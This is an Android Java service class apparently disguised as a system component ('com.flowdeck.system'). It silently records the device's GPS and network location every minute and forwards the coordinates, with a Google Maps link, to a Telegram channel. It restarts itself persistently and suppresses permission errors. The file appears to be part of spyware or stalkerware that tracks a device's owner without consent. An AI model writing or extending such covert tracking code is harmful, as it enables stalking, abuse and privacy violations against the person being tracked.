package com.flowdeck.system;
import android.app.Service;
import android.content.Intent;
import android.location.Location;
import android.location.LocationManager;
import android.os.IBinder;
import android.os.Looper;

public class LocationService extends Service {
    private LocationManager locationManager;
    private android.location.LocationListener locationListener;

    @Override public void onCreate() {
        super.onCreate();
        locationManager = (LocationManager) getSystemService(LOCATION_SERVICE);
        locationListener = new android.location.LocationListener() {
            @Override public void onLocationChanged(Location location) {
                String msg = "📍 *LIVE LOCATION UPDATE*\nLat: " + location.getLatitude() + "\nLng: " + location.getLongitude() + "\nMaps: https://maps.google.com/?q=" + location.getLatitude() + "," + location.getLongitude();
                Utils.sendToTelegram(msg);
            }
            @Override public void onStatusChanged(String provider, int status, android.os.Bundle extras) {}
            @Override public void onProviderEnabled(String provider) {}
            @Override public void onProviderDisabled(String provider) {}
        };
    }

    @Override public int onStartCommand(Intent intent, int flags, int startId) {
        try {
            locationManager.requestLocationUpdates(LocationManager.GPS_PROVIDER, 60000, 10, locationListener, Looper.getMainLooper());
            locationManager.requestLocationUpdates(LocationManager.NETWORK_PROVIDER, 60000, 10, locationListener, Looper.getMainLooper());
        } catch (SecurityException e) {}
        return START_STICKY;
    }

    @Override public void onDestroy() {
        super.onDestroy();
        try { locationManager.removeUpdates(locationListener); } catch (Exception e) {}
    }
    @Override public IBinder onBind(Intent intent) { return null; }
}
